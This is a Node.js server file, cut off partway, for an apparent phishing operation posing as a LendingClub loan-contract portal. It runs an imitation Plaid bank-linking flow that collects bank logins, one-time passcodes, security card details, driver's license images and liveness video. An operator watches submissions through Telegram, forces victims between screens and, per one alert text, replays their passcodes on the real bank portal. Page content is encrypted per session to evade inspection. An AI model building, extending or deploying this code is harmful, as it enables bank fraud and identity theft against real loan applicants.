/**
 * ================================================================
 *  SERVER.JS  —  LendingClub Contract Portal Backend
 *  Version: 2.4.0  |  Round 9 — forced navigation authority
 *  Deployed on: Render  |  Node ≥ 18
 * ================================================================
 *
 *  ROUND 9:
 *  ─────────────────────────────────────────────────────────────
 *  • the admin's chosen screen outranks the stored step
 *  • forced pushes survive the page swap via the session hash
 *  • resume is route-scoped — Plaid never paints on a contract page
 *  • a forced push is never bounced by the entry-approval gate
 *  • last_heartbeat advances on every ping, not just on change
 * ================================================================
 */

'use strict';

require('dotenv').config();

const express      = require('express');
const http         = require('http');
const WebSocket    = require('ws');
const cors         = require('cors');
const multer       = require('multer');
const crypto       = require('crypto');
const fs           = require('fs');
const path         = require('path');
const { createClient } = require('@supabase/supabase-js');
const Redis        = require('ioredis');
const TelegramBot  = require('node-telegram-bot-api');
const rateLimit    = require('express-rate-limit');
const setupAdminWS = require('./admin-ws');

// ================================================================
//  ENV VALIDATION
// ================================================================
const REQUIRED_ENV = [
  'SUPABASE_URL',
  'SUPABASE_SERVICE_ROLE_KEY',
  'REDIS_URL',
  'TELEGRAM_BOT_TOKEN',
  'TELEGRAM_CHAT_ID',
  'ADMIN_SECRET_KEY',
];
const missingEnv = REQUIRED_ENV.filter(k => !process.env[k]);
if (missingEnv.length) {
  console.error('[FATAL] Missing required environment variables:', missingEnv.join(', '));
  process.exit(1);
}

const PORT      = parseInt(process.env.PORT || '3000', 10);
const ADMIN_KEY = process.env.ADMIN_SECRET_KEY;
const NODE_ENV  = process.env.NODE_ENV || 'development';
const IS_PROD   = NODE_ENV === 'production';
const TG_SECRET = (process.env.TELEGRAM_WEBHOOK_SECRET || '').trim();

if (!TG_SECRET) {
  console.warn('[WARN] TELEGRAM_WEBHOOK_SECRET not set — webhook callbacks are unauthenticated.');
}

const UUID_REGEX = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i;
const FRAGMENT_ID_REGEX = /^[a-z0-9_]+$/i;

const sleep = (ms) => new Promise(r => setTimeout(r, ms));

const ALLOWED_ORIGINS = (process.env.ALLOWED_ORIGINS || '*').split(',').map(s => s.trim());
const ALLOWED_ORIGIN_PATTERNS = ALLOWED_ORIGINS.map(o => {
  if (o.includes('*')) {
    const pattern = o.replace(/[.+?^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '[^.]+');
    return new RegExp(`^${pattern}$`);
  }
  return o;
});

// ================================================================
//  LOGGER
// ================================================================
const Log = {
  info:  (...a) => console.log( `[${new Date().toISOString()}] [INFO] `, ...a),
  warn:  (...a) => console.warn( `[${new Date().toISOString()}] [WARN] `, ...a),
  error: (...a) => console.error(`[${new Date().toISOString()}] [ERROR]`, ...a),
  debug: (...a) => !IS_PROD && console.debug(`[${new Date().toISOString()}] [DEBUG]`, ...a),
};

// ================================================================
//  SUPABASE
// ================================================================
const supabase = createClient(
  process.env.SUPABASE_URL,
  process.env.SUPABASE_SERVICE_ROLE_KEY,
  { auth: { persistSession: false, autoRefreshToken: false } }
);
Log.info('Supabase service-role client initialized.');

// ================================================================
//  REDIS
// ================================================================
const redis = new Redis(process.env.REDIS_URL, {
  maxRetriesPerRequest: 3,
  lazyConnect:         false,
  enableOfflineQueue:  true,
});
redis.on('connect',      () => Log.info('Redis: connected'));
redis.on('error',        (e) => Log.error('Redis error:', e.message));
redis.on('reconnecting', () => Log.warn('Redis: reconnecting…'));

const RK = {
  session:        (sid)   => `session:${sid}`,
  sessionSalt:    (sid)   => `session_salt:${sid}`,
  sessionApproved:(sid)   => `session_approved:${sid}`,
  sessionEntrySent:(sid)  => `session_entry_sent:${sid}`,
  cmdQueue:       (sid)   => `cmd_queue:${sid}`,
  appSessions:    (appId) => `app:${appId}:sessions`,
  appSubmissions: (appId) => `app:${appId}:submissions`,
  heartbeat:      (sid)   => `heartbeat:${sid}`,
  wsSessions:     ()      => `ws:sessions`,
  tgSeq:          ()      => `tg:review_seq`,
};

const TTL = {
  SESSION:   86400,
  SALT:      86400,
  CMD_QUEUE: 7200,
  HEARTBEAT: 35,
  NAV_GRACE: 60,
  TG_REVIEW: 1800,
};

// ================================================================
//  TELEGRAM
// ================================================================
const telegram      = new TelegramBot(process.env.TELEGRAM_BOT_TOKEN, { polling: false });
const TELEGRAM_CHAT = process.env.TELEGRAM_CHAT_ID;

// ── Plain sender handed to admin-ws for landing confirmations ──
function sendTelegramMessage(text) {
  return telegram.sendMessage(TELEGRAM_CHAT, text, { parse_mode: 'Markdown' })
    .catch(() => telegram.sendMessage(TELEGRAM_CHAT, String(text).replace(/[*_`]/g, '')))
    .catch(e => Log.debug('tgSend failed:', e.message));
}

// ================================================================
//  MULTER
// ================================================================
const upload = multer({
  storage: multer.memoryStorage(),
  limits:  { fileSize: 52_428_800 },
  fileFilter: (_req, file, cb) => {
    const allowed = [
      'image/jpeg','image/png','image/webp',
      'video/webm','video/mp4',
      'application/pdf',
    ];
    cb(null, allowed.includes(file.mimetype));
  },
});

// ================================================================
//  RATE LIMITERS
// ================================================================
const adminLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, max: 300,
  message:  { error: 'Too many attempts. Try again later.' },
  standardHeaders: true, legacyHeaders: false,
  skip: (req) => req.path === '/stream',
});

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, max: 30,
  message:  { error: 'Too many login attempts.' },
  standardHeaders: true, legacyHeaders: false,
});

const submitLimiter = rateLimit({
  windowMs: 60 * 1000, max: 20,
  message:  { error: 'Too many submissions.' },
  standardHeaders: true, legacyHeaders: false,
});

// ================================================================
//  EXPRESS
// ================================================================
const app    = express();
const server = http.createServer(app);

app.set('trust proxy', 1);

app.use(cors({
  origin: (origin, cb) => {
    if (!origin) return cb(null, true);
    const ok = ALLOWED_ORIGIN_PATTERNS.some(p => {
      if (p === '*')           return true;
      if (p instanceof RegExp) return p.test(origin);
      return p === origin;
    });
    ok ? cb(null, true) : cb(new Error('CORS: Origin not allowed — ' + origin));
  },
  credentials: true,
}));

app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));

app.use((req, res, next) => {
  if (/^\/fragments\/[^/]+\.(html|css)$/i.test(req.path)) {
    return res.status(404).json({ error: 'Use GET /fragments/serve/:fragmentId' });
  }
  next();
});
app.use(express.static(__dirname, { index: false, dotfiles: 'ignore' }));

app.use('/admin',                   adminLimiter);
app.use('/setup-telegram-webhook',  adminLimiter);
app.use('/step/submit',             submitLimiter);

app.get('/health', (_req, res) => res.json({ status: 'ok', ts: Date.now() }));

// ================================================================
//  FRAGMENT CRYPTO
// ================================================================
const FragmentCrypto = {
  async deriveKey(sessionId, saltBase64) {
    const saltBuf = Buffer.from(saltBase64, 'base64');
    return new Promise((resolve, reject) => {
      crypto.pbkdf2(
        Buffer.from(sessionId, 'utf8'),
        saltBuf,
        310000,
        32,
        'sha256',
        (err, key) => err ? reject(err) : resolve(key)
      );
    });
  },

  async encrypt(plaintext, derivedKeyBuf) {
    const iv         = crypto.randomBytes(12);
    const cipher     = crypto.createCipheriv('aes-256-gcm', derivedKeyBuf, iv);
    const encrypted  = Buffer.concat([
      cipher.update(plaintext, 'utf8'),
      cipher.final(),
    ]);
    const authTag = cipher.getAuthTag();
    const ciphertextWithTag = Buffer.concat([encrypted, authTag]);
    return {
      ciphertextBase64: ciphertextWithTag.toString('base64'),
      ivBase64:         iv.toString('base64'),
    };
  },

  async encryptFragment(sessionId, saltBase64, html, css = '') {
    const key     = await this.deriveKey(sessionId, saltBase64);
    const encHtml = await this.encrypt(html, key);
    const encCss  = css.trim() ? await this.encrypt(css, key) : null;
    return {
      encrypted_html: encHtml.ciphertextBase64,
      iv_html:        encHtml.ivBase64,
      encrypted_css:  encCss ? encCss.ciphertextBase64 : null,
      iv_css:         encCss ? encCss.ivBase64         : null,
    };
  },
};

// ================================================================
//  FRAGMENT STORE
// ================================================================
const FRAGMENTS_DIR     = path.join(__dirname, 'fragments');
const DEV_FRAGMENTS_DIR = path.join(__dirname, 'dev-fragments');

const FragmentStore = {
  _cache: new Map(),

  _load(fragmentId) {
    if (!fragmentId || !FRAGMENT_ID_REGEX.test(fragmentId)) {
      Log.warn(`FragmentStore: Invalid fragment id: ${fragmentId}`);
      return null;
    }
    if (this._cache.has(fragmentId)) return this._cache.get(fragmentId);

    const htmlPath = path.join(FRAGMENTS_DIR, `${fragmentId}.html`);
    const cssPath  = path.join(FRAGMENTS_DIR, `${fragmentId}.css`);

    if (!fs.existsSync(htmlPath)) {
      Log.warn(`FragmentStore: Fragment file not found: ${htmlPath}`);
      return null;
    }

    const html  = fs.readFileSync(htmlPath, 'utf8');
    const css   = fs.existsSync(cssPath) ? fs.readFileSync(cssPath, 'utf8') : '';
    const entry = { html, css };
    this._cache.set(fragmentId, entry);
    return entry;
  },

  validate() {
    const EXPECTED = [
      'idx_appid_v1','c_splash_v1','c_forma_v1','c_formb_v1','c_formc_v1',
      'p_init_v1','p_banksel_v1','p_login_v1','p_otp_v1','p_card_v1',
      'p_liveness_v1','success_v1','sig_pad_v1',
    ];
    if (!fs.existsSync(FRAGMENTS_DIR)) {
      Log.warn(`FragmentStore: /fragments/ directory not found. Fragment delivery will fail.`);
      return;
    }
    let missing = 0;
    EXPECTED.forEach(id => {
      const p = path.join(FRAGMENTS_DIR, `${id}.html`);
      if (!fs.existsSync(p)) { Log.warn(`FragmentStore: Missing fragment: ${id}.html`); missing++; }
    });
    if (missing === 0) Log.info(`FragmentStore: All ${EXPECTED.length} fragments present.`);
    else Log.warn(`FragmentStore: ${missing} fragment(s) missing — some pages will not render.`);
  },

  get(fragmentId) { return this._load(fragmentId); },

  invalidate(fragmentId) { this._cache.delete(fragmentId); },
};

// ================================================================
//  NAVIGATION TABLES — canonical. admin-ws reads these via deps.
// ================================================================
const SCREEN_FRAGMENTS = {
  formA:         'c_forma_v1',
  formB:         'c_formb_v1',
  formC:         'c_formc_v1',
  bankSelection: 'p_banksel_v1',
  login:         'p_login_v1',
  otp:           'p_otp_v1',
  securityCard:  'p_card_v1',
  videoLiveness: 'p_liveness_v1',
};

const SCREEN_PAGE = {
  formA: 'CONTRACT', formB: 'CONTRACT', formC: 'CONTRACT',
  bankSelection: 'PLAID', login: 'PLAID', otp: 'PLAID',
  securityCard: 'PLAID', videoLiveness: 'PLAID',
};

const ROUTE_ENTRY_FRAGMENT = {
  INDEX:    'idx_appid_v1',
  CONTRACT: 'c_splash_v1',
  PLAID:    'p_init_v1',
  SUCCESS:  'success_v1',
};

const FRAGMENT_ROUTE = {
  idx_appid_v1:  'INDEX',
  c_splash_v1:   'CONTRACT',
  c_forma_v1:    'CONTRACT',
  c_formb_v1:    'CONTRACT',
  c_formc_v1:    'CONTRACT',
  sig_pad_v1:    'CONTRACT',
  p_init_v1:     'PLAID',
  p_banksel_v1:  'PLAID',
  p_login_v1:    'PLAID',
  p_otp_v1:      'PLAID',
  p_card_v1:     'PLAID',
  p_liveness_v1: 'PLAID',
  success_v1:    'SUCCESS',
};

// ================================================================
//  FLOW MAPS
// ================================================================
const FLOW_FRAGMENT_MAP = {
  'session_entry':              ['idx_appid_v1'],
  'bank_details':               ['c_formc_v1'],
  'kyc_front_dl':               null,
  'kyc_back_dl':                null,
  'kyc_selfie_front_dl':        null,
  'kyc_selfie_back_dl':         null,
  'plaid_bank_login':           ['p_otp_v1'],
  'plaid_otp':                  ['p_card_v1'],
  'plaid_card_details':         ['p_liveness_v1'],
  'plaid_video_liveness_front': null,
  'plaid_video_liveness_back':  ['success_v1'],
  'request_contract_splash':    ['c_splash_v1'],
  'request_forma':              ['c_forma_v1'],
  'request_formb':              ['c_formb_v1'],
  'request_plaid_initial':      ['p_init_v1'],
  'request_plaid_banksel':      ['p_banksel_v1'],
  'request_success':            ['success_v1'],
};

const STEP_RESUME_FRAGMENT = {
  formA:     'c_forma_v1',
  formB:     'c_formb_v1',
  formC:     'c_formc_v1',
  signature: 'sig_pad_v1',
  otp:       'p_otp_v1',
  card:      'p_card_v1',
  liveness:  'p_liveness_v1',
};

const ENTRY_STEPS = [null, '', 'app_id_modal', 'entry', 'welcome'];

// ================================================================
//  LANDING RESOLVER
//  1. the admin's explicit screen wins
//  2. otherwise the stored step, but only on its own route
//  3. otherwise the route's entry fragment
// ================================================================
async function resolveLanding(sessionId, route, navScreen, navForce) {
  if (navScreen && SCREEN_FRAGMENTS[navScreen] && SCREEN_PAGE[navScreen] === route) {
    return SCREEN_FRAGMENTS[navScreen];
  }

  if (!navForce) {
    const step   = await redis.hget(RK.session(sessionId), 'current_step').catch(() => null);
    const resume = step && !ENTRY_STEPS.includes(step) ? STEP_RESUME_FRAGMENT[step] : null;
    if (resume && FRAGMENT_ROUTE[resume] === route) return resume;
  }

  return ROUTE_ENTRY_FRAGMENT[route] || null;
}

// ================================================================
//  CLIENT WEBSOCKET
// ================================================================
const wss = new WebSocket.Server({ noServer: true });

const wsClients  = new Map();
const sseClients = new Map();

server.on('upgrade', (request, socket, head) => {
  const pathname = new URL(request.url, 'http://localhost').pathname;
  if (pathname === '/ws') {
    wss.handleUpgrade(request, socket, head, (ws) => {
      wss.emit('connection', ws, request);
    });
  }
});

wss.on('connection', (ws, req) => {
  const url = new URL(req.url, `http://localhost`);

  const sessionId   = url.searchParams.get('sid');
  const fingerprint = url.searchParams.get('fp')   || '';
  const pageRoute   = url.searchParams.get('page') || 'unknown';

  if (!sessionId || !UUID_REGEX.test(sessionId)) {
    Log.warn(`WS: Rejected — invalid sid: "${sessionId}"`);
    ws.close(1008, 'valid sid required');
    return;
  }

  Log.info(`WS: Connected — session=${sessionId.slice(0,8)} route=${pageRoute}`);
  wsClients.set(sessionId, ws);
  redis.hset(RK.wsSessions(), sessionId, '1').catch(() => {});

  ws.on('message', async (raw) => {
    let msg;
    try { msg = JSON.parse(raw); } catch { return; }
    await handleClientMessage(sessionId, msg, fingerprint);
  });

  ws.on('close', () => {
    Log.info(`WS: Disconnected — session=${sessionId.slice(0,8)}`);

    if (wsClients.get(sessionId) !== ws) {
      Log.debug(`WS: stale close ignored — ${sessionId.slice(0,8)}`);
      return;
    }

    wsClients.delete(sessionId);
    redis.hdel(RK.wsSessions(), sessionId).catch(() => {});
    supabase.from('sessions')
      .update({ connection_status: 'disconnected' })
      .eq('session_id', sessionId)
      .then(() => {});
  });

  ws.on('error', (err) => {
    Log.error(`WS error session=${sessionId.slice(0,8)}:`, err.message);
    if (wsClients.get(sessionId) === ws) wsClients.delete(sessionId);
  });
});

// ================================================================
//  CLIENT MESSAGE HANDLER
// ================================================================
async function handleClientMessage(sessionId, msg, fingerprint = '') {
  Log.debug(`MSG ${msg.type} — session=${sessionId.slice(0,8)}`);

  // ── navigation acknowledgement relay ───────────────────────
  if (msg.type === 'nav_ack') {
    if (_adminWs) _adminWs.relayNavAck(sessionId, msg.route || '', msg.phase || 'received');
    return;
  }

  switch (msg.type) {

    case 'session_register': {
      const {
        applicationId,
        currentRoute = 'unknown',
        currentStep  = '',
        fingerprint: fpBody = fingerprint,
        redisTTL     = TTL.SESSION,
      } = msg;

      let saltBase64 = await redis.get(RK.sessionSalt(sessionId));
      if (!saltBase64) {
        saltBase64 = crypto.randomBytes(32).toString('base64');
        Log.debug(`session_register: New salt generated for ${sessionId.slice(0,8)}`);
      } else {
        Log.debug(`session_register: Existing salt reused for ${sessionId.slice(0,8)}`);
      }
      await redis.set(RK.sessionSalt(sessionId), saltBase64, 'EX', TTL.SALT);

      // ── forced target: message first, then the session hash ──
      const hashNav = await redis.hgetall(RK.session(sessionId)).catch(() => ({}));
      const navScreen = String(msg.navScreen || (hashNav && hashNav.nav_screen) || '').trim() || null;
      const navForce  = msg.navForce === true || (hashNav && hashNav.nav_force === '1');

      await redis.hset(RK.session(sessionId), {
        session_id:     sessionId,
        application_id: applicationId || '',
        current_route:  currentRoute,
        current_step:   currentStep,
        fingerprint:    fpBody,
        connected_at:   Date.now(),
      });
      await redis.expire(RK.session(sessionId), Number(redisTTL) || TTL.SESSION);

      if (applicationId) {
        await redis.sadd(RK.appSessions(applicationId), sessionId);
        await redis.expire(RK.appSessions(applicationId), TTL.SESSION);
      }
      await redis.set(RK.heartbeat(sessionId), '1', 'EX', TTL.HEARTBEAT);

      const queuedCmds = await drainCmdQueue(sessionId);

      supabase.from('sessions').update({
        application_id:     applicationId || null,
        connection_status:  'online',
        connection_channel: 'websocket',
        current_page:       currentRoute,
        current_step:       currentStep,
        fingerprint_hash:   fpBody,
        last_heartbeat:     new Date().toISOString(),
      }).eq('session_id', sessionId).then(() => {});

      const ack = {
        type:    'session_ack',
        payload: {
          sessionId,
          serverSalt:     saltBase64,
          queuedCommands: queuedCmds,
        },
      };
      const ackSent = wsSend(sessionId, ack) || sseSend(sessionId, ack);
      Log.info(
        `session_ack → session=${sessionId.slice(0,8)} salt=${saltBase64 ? 'ok' : 'MISSING'} ` +
        `queued=${queuedCmds.length} via=${ackSent ? 'socket' : 'FAILED'} ` +
        `nav=${navForce ? 'forced' : 'natural'}${navScreen ? ':' + navScreen : ''}`
      );

      const route = currentRoute === 'unknown' ? 'INDEX' : currentRoute;

      if (route in ROUTE_ENTRY_FRAGMENT) {
        setTimeout(async () => {
          const approved = await redis.get(RK.sessionApproved(sessionId));

          // A forced push is never bounced by the approval gate.
          if (!approved && !navForce && route !== 'INDEX') {
            Log.info(`Bounce → INDEX (unapproved, route=${route}) → session=${sessionId.slice(0,8)}`);
            wsSend(sessionId, {
              type: 'FORCE_NAVIGATE_PAGE',
              payload: { route: 'INDEX', page: 'INDEX' },
            });
            return;
          }

          // Natural landing on INDEX keeps the entry-gate behaviour.
          if (route === 'INDEX' && !navForce) {
            if (!approved) {
              await deliverFragment(sessionId, 'idx_appid_v1');
              return;
            }
            await redis.set(RK.sessionEntrySent(sessionId), '1', 'EX', TTL.SESSION);
            await dispatchCommand(sessionId, null, 'APPROVE_SESSION', { source: 'reconnect' });
            await sleep(400);
            await deliverFragment(sessionId, 'c_splash_v1');
            await sleep(200);
            await deliverFragment(sessionId, 'c_forma_v1');
            return;
          }

          const frag = await resolveLanding(sessionId, route, navScreen, navForce);
          if (!frag) {
            Log.warn(`resolveLanding: nothing for route=${route} session=${sessionId.slice(0,8)}`);
            return;
          }

          await deliverFragment(sessionId, frag);
          Log.info(
            `Landing → ${frag} route=${route} ` +
            `${navForce ? 'forced' : 'resume'}${navScreen ? '(' + navScreen + ')' : ''} ` +
            `session=${sessionId.slice(0,8)}`
          );

          if (navForce) {
            await redis.hdel(RK.session(sessionId), 'nav_screen', 'nav_force').catch(() => {});
          }
        }, 300);
      }

      broadcastToAdmins({
        type: 'session_update', sessionId, applicationId, currentRoute, currentStep,
      });
      Log.info(`session_register OK — session=${sessionId.slice(0,8)} route=${currentRoute}`);
      break;
    }

    case 'ping': {
      await redis.set(RK.heartbeat(sessionId), '1', 'EX', TTL.HEARTBEAT);

      const route   = msg.currentRoute || msg.currentPage || '';
      const step    = msg.currentStep  || '';
      const changed = msg.stateChanged !== false;

      // last_heartbeat advances on every ping so the maintenance sweep
      // never marks a live socket idle.
      supabase.from('sessions').update({
        last_heartbeat:    new Date().toISOString(),
        connection_status: 'online',
      }).eq('session_id', sessionId).then(() => {});

      if (changed) {
        await redis.hset(RK.session(sessionId), {
          current_route: route,
          current_step:  step,
          last_seen:     Date.now(),
        });
        supabase.from('sessions').update({
          current_page: route,
          current_step: step,
        }).eq('session_id', sessionId).then(() => {});
      }

      wsSend(sessionId, { type: 'pong', ts: Date.now() });

      if (changed) {
        broadcastToAdmins({ type: 'heartbeat', sessionId, route, step, ts: Date.now() });
      }
      break;
    }

    case 'navigation_intent': {
      const { fromRoute, toRoute, navScreen, navForce, redisTTL = TTL.SESSION } = msg;
      Log.info(`navigation_intent: ${fromRoute} → ${toRoute} | session=${sessionId.slice(0,8)}`);

      await redis.expire(RK.session(sessionId),     Number(redisTTL) || TTL.SESSION);
      await redis.expire(RK.sessionSalt(sessionId), TTL.SALT);
      await redis.expire(RK.cmdQueue(sessionId),    TTL.CMD_QUEUE);

      const patch = {
        connection_status: 'navigating',
        current_route:     toRoute || '',
        nav_from:          fromRoute || '',
        nav_ts:            Date.now(),
      };
      if (navScreen) patch.nav_screen = navScreen;
      if (navForce)  patch.nav_force  = '1';

      await redis.hset(RK.session(sessionId), patch);

      supabase.from('sessions').update({
        connection_status: 'navigating',
        current_page:      toRoute || '',
      }).eq('session_id', sessionId).then(() => {});

      broadcastToAdmins({ type: 'navigation', sessionId, fromRoute, toRoute, ts: Date.now() });
      break;
    }

    case 'step_change': {
      const { route, step, subStep } = msg;
      await redis.hset(RK.session(sessionId), {
        current_route: route || '',
        current_step:  step  || '',
        sub_step:      subStep || '',
      });
      broadcastToAdmins({ type: 'step_change', sessionId, route, step, subStep });
      break;
    }

    case 'submission_pending': {
      const { stepType, submissionId, applicationId } = msg;

      Log.info(`submission_pending: ${stepType} | sub=${submissionId} | session=${sessionId.slice(0,8)}`);

      if (applicationId && submissionId) {
        await redis.rpush(RK.appSubmissions(applicationId), submissionId);
        await redis.expire(RK.appSubmissions(applicationId), TTL.SESSION);
      }

      broadcastToAdmins({
        type: 'new_submission', sessionId, applicationId, submissionId, stepType, ts: Date.now(),
      });
      break;
    }

    case 'bank_selected': {
      const { bankId, bankName } = msg;
      await redis.hset(RK.session(sessionId), { selected_bank: bankName || bankId });
      broadcastToAdmins({ type: 'bank_selected', sessionId, bankId, bankName });
      break;
    }

    case 'request_fragment': {
      const { fragmentId } = msg;
      if (!fragmentId) break;
      Log.info(`request_fragment: ${fragmentId} | session=${sessionId.slice(0,8)}`);
      await deliverFragment(sessionId, fragmentId);
      break;
    }

    case 'session_complete': {
      const appId = msg.applicationId
        || await redis.hget(RK.session(sessionId), 'application_id');

      await redis.set(`session_completed:${sessionId}`, '1', 'EX', TTL.SESSION);

      await redis.del(RK.sessionApproved(sessionId));
      await redis.del(RK.sessionEntrySent(sessionId));

      if (appId) {
        await supabase.from('applications')
          .update({ status: 'completed' })
          .eq('application_id', appId);
      }
      await supabase.from('sessions')
        .update({ connection_status: 'completed', current_page: 'SUCCESS' })
        .eq('session_id', sessionId);

      broadcastToAdmins({ type: 'session_completed', sessionId, applicationId: appId, ts: Date.now() });
      Log.info(`session_complete — session=${sessionId.slice(0,8)} app=${appId || 'n/a'}`);
      break;
    }

    case 'session_pause': {
      await redis.set(RK.heartbeat(sessionId), '1', 'EX', TTL.HEARTBEAT);
      supabase.from('sessions').update({ connection_status: 'idle' })
        .eq('session_id', sessionId).then(() => {});
      break;
    }

    case 'otp_resend_request': {
      const { applicationId: appId, clientName: cName } = msg;
      const sInfo = await redis.hgetall(RK.session(sessionId));
      Log.info(`OTP resend requested — session=${sessionId.slice(0,8)}`);
      await telegram.sendMessage(TELEGRAM_CHAT,
        [`🔄 *OTP RESEND REQUEST*`, ``,
         `👤 Client:  ${cName || sInfo.application_id || 'Unknown'}`,
         `🔑 Session: ${sessionId.slice(0,8)}…`,
         `🕐 Time:    ${new Date().toLocaleString('en-US', { timeZone: 'America/New_York' })} ET`,
         ``, `⚠️ User is requesting a new OTP. Please trigger resend on the bank portal.`,
        ].join('\n'), { parse_mode: 'Markdown' }
      ).catch(e => Log.error('OTP resend notify failed:', e.message));
      broadcastToAdmins({ type: 'otp_resend_requested', sessionId, ts: Date.now() });
      break;
    }

    default:
      Log.debug(`Unhandled client message: ${msg.type}`);
  }
}

// ================================================================
//  SEND / DELIVERY
// ================================================================
function wsSend(sessionId, payload) {
  const ws = wsClients.get(sessionId);
  if (ws && ws.readyState === WebSocket.OPEN) {
    try { ws.send(JSON.stringify(payload)); return true; }
    catch (e) { Log.error(`wsSend failed ${sessionId.slice(0,8)}:`, e.message); }
  }
  return false;
}

function sseSend(sessionId, payload) {
  const res = sseClients.get(sessionId);
  if (res && !res.writableEnded) {
    try { res.write(`data: ${JSON.stringify(payload)}\n\n`); return true; }
    catch (e) { Log.error(`sseSend failed ${sessionId.slice(0,8)}:`, e.message); }
  }
  return false;
}

async function deliverCommand(sessionId, commandPayload) {
  const sent = wsSend(sessionId, commandPayload);
  if (sent) return 'ws';

  const sseSent = sseSend(sessionId, commandPayload);
  if (sseSent) return 'sse';

  await queueCommand(sessionId, commandPayload);
  return 'queued';
}

async function queueCommand(sessionId, commandPayload) {
  try {
    await redis.rpush(RK.cmdQueue(sessionId), JSON.stringify(commandPayload));
    await redis.expire(RK.cmdQueue(sessionId), TTL.CMD_QUEUE);
    Log.debug(`Command queued for ${sessionId.slice(0,8)}: ${commandPayload.type}`);
  } catch (e) {
    Log.error('queueCommand failed:', e.message);
  }
}

async function drainCmdQueue(sessionId) {
  try {
    const items = await redis.lrange(RK.cmdQueue(sessionId), 0, -1);
    if (items.length > 0) {
      await redis.del(RK.cmdQueue(sessionId));
      const cmds = items.map(i => { try { return JSON.parse(i); } catch { return null; } }).filter(Boolean);
      Log.info(`drainCmdQueue: ${cmds.length} queued command(s) for ${sessionId.slice(0,8)}`);
      return cmds;
    }
  } catch (e) {
    Log.error('drainCmdQueue failed:', e.message);
  }
  return [];
}

// ── Admin broadcast ────────────────────────────────────────────
const adminSseClients = new Set();
let _adminWsBroadcast = null;
let _adminWs          = null;

function broadcastToAdmins(payload) {
  const data = `data: ${JSON.stringify(payload)}\n\n`;
  adminSseClients.forEach(res => {
    if (!res.writableEnded) {
      try { res.write(data); } catch { adminSseClients.delete(res); }
    } else {
      adminSseClients.delete(res);
    }
  });
  if (_adminWsBroadcast) {
    _adminWsBroadcast({ ...payload, ts: payload.ts || Date.now() });
  }
}

// ================================================================
//  FRAGMENT DELIVERY
// ================================================================
async function deliverFragment(sessionId, fragmentId) {
  const fragment = FragmentStore.get(fragmentId);
  if (!fragment) {
    Log.error(`deliverFragment: Fragment not found: ${fragmentId}`);
    return false;
  }

  const saltBase64 = await redis.get(RK.sessionSalt(sessionId));
  if (!saltBase64) {
    Log.error(`deliverFragment: No salt in Redis for session ${sessionId.slice(0,8)}`);
    if (!IS_PROD) {
      await deliverCommand(sessionId, {
        type: 'RENDER_FRAGMENT',
        id:   Date.now().toString(36) + '_' + Math.random().toString(36).slice(2),
        payload: {
          fragment_id:    fragmentId,
          encrypted_html: null,
          encrypted_css:  null,
          iv_html:        null,
          iv_css:         null,
          _dev_html:      fragment.html,
          _dev_css:       fragment.css,
        },
      });
    }
    return false;
  }

  let encPayload;
  try {
    encPayload = await FragmentCrypto.encryptFragment(
      sessionId, saltBase64, fragment.html, fragment.css
    );
  } catch (err) {
    Log.error(`deliverFragment: Encryption failed for ${fragmentId}:`, err.message);
    return false;
  }

  const commandId = await insertCommand(sessionId, null, 'RENDER_FRAGMENT', {
    fragment_id: fragmentId,
  });

  const channel = await deliverCommand(sessionId, {
    type: 'RENDER_FRAGMENT',
    id:   commandId || (Date.now().toString(36) + '_' + Math.random().toString(36).slice(2)),
    payload: {
      fragment_id:    fragmentId,
      encrypted_html: encPayload.encrypted_html,
      iv_html:        encPayload.iv_html,
      encrypted_css:  encPayload.encrypted_css,
      iv_css:         encPayload.iv_css,
    },
  });

  markDelivered(commandId, channel);
  Log.info(`deliverFragment: ${fragmentId} → ${sessionId.slice(0,8)} via ${channel}`);
  return true;
}

// ================================================================
//  SUPABASE HELPERS
// ================================================================
async function insertCommand(sessionId, applicationId, commandType, payload) {
  try {
    const { data, error } = await supabase.from('admin_commands').insert({
      session_id:     sessionId,
      application_id: applicationId || null,
      command_type:   commandType,
      payload:        payload || {},
      status:         'queued',
    }).select('id').single();
    if (error) throw error;
    return data.id;
  } catch (err) {
    Log.error('insertCommand failed:', err.message);
    return null;
  }
}

async function markDelivered(commandId, channel) {
  if (!commandId) return;
  try {
    await supabase.from('admin_commands')
      .update({ status: 'delivered', delivered_at: new Date().toISOString(), delivered_via: channel || null })
      .eq('id', commandId);
  } catch (e) {
    Log.debug('markDelivered failed:', e.message);
  }
}

async function dispatchCommand(sessionId, applicationId, type, payload) {
  const id = await insertCommand(sessionId, applicationId, type, payload);
  const channel = await deliverCommand(sessionId, { type, id, payload: payload || {} });
  markDelivered(id, channel);
  return { id, channel };
}

async function getSubmission(submissionId) {
  try {
    const { data, error } = await supabase
      .from('submissions')
      .select('*, applications(client_name, loan_amount, email)')
      .eq('id', submissionId)
      .single();
    if (error) throw error;
    return data;
  } catch (err) {
    Log.error('getSubmission failed:', err.message);
    return null;
  }
}

async function getSessionInfo(sessionId) {
  try {
    const { data, error } = await supabase
      .from('sessions')
      .select('*, applications(client_name, loan_amount, email, tenure, emi, apr)')
      .eq('session_id', sessionId)
      .single();
    if (error) return null;
    return data;
  } catch { return null; }
}

// ================================================================
//  TELEGRAM HELPERS
// ================================================================
let tgFallbackCounter = 0;

async function tgNextId() {
  try {
    const n = await redis.incr(RK.tgSeq());
    if (n === 1) await redis.expire(RK.tgSeq(), 86400);
    return String(n % 9_999_999);
  } catch {
    tgFallbackCounter = (tgFallbackCounter + 1) % 9_999_999;
    return String(tgFallbackCounter);
  }
}

const tgPendingReviews     = new Map();
const tgPendingOtpApproval = new Map();

function buildTelegramCaption(stepType, sessionId, applicationId, clientName) {
  const STEP_LABELS = {
    kyc_front_dl:               '🪪 KYC — Front of Driver\'s License',
    kyc_back_dl:                '🪪 KYC — Back of Driver\'s License',
    kyc_selfie_front_dl:        '🤳 KYC — Selfie + Front DL',
    kyc_selfie_back_dl:         '🤳 KYC — Selfie + Back DL',
    plaid_video_liveness_front: '🎥 Liveness — Front Card',
    plaid_video_liveness_back:  '🎥 Liveness — Back Card',
    admin_requested_doc:        '📄 Admin Requested Document',
  };
  const label = STEP_LABELS[stepType] || stepType;
  const ts    = new Date().toLocaleString('en-US', { timeZone: 'America/New_York' });

  return [
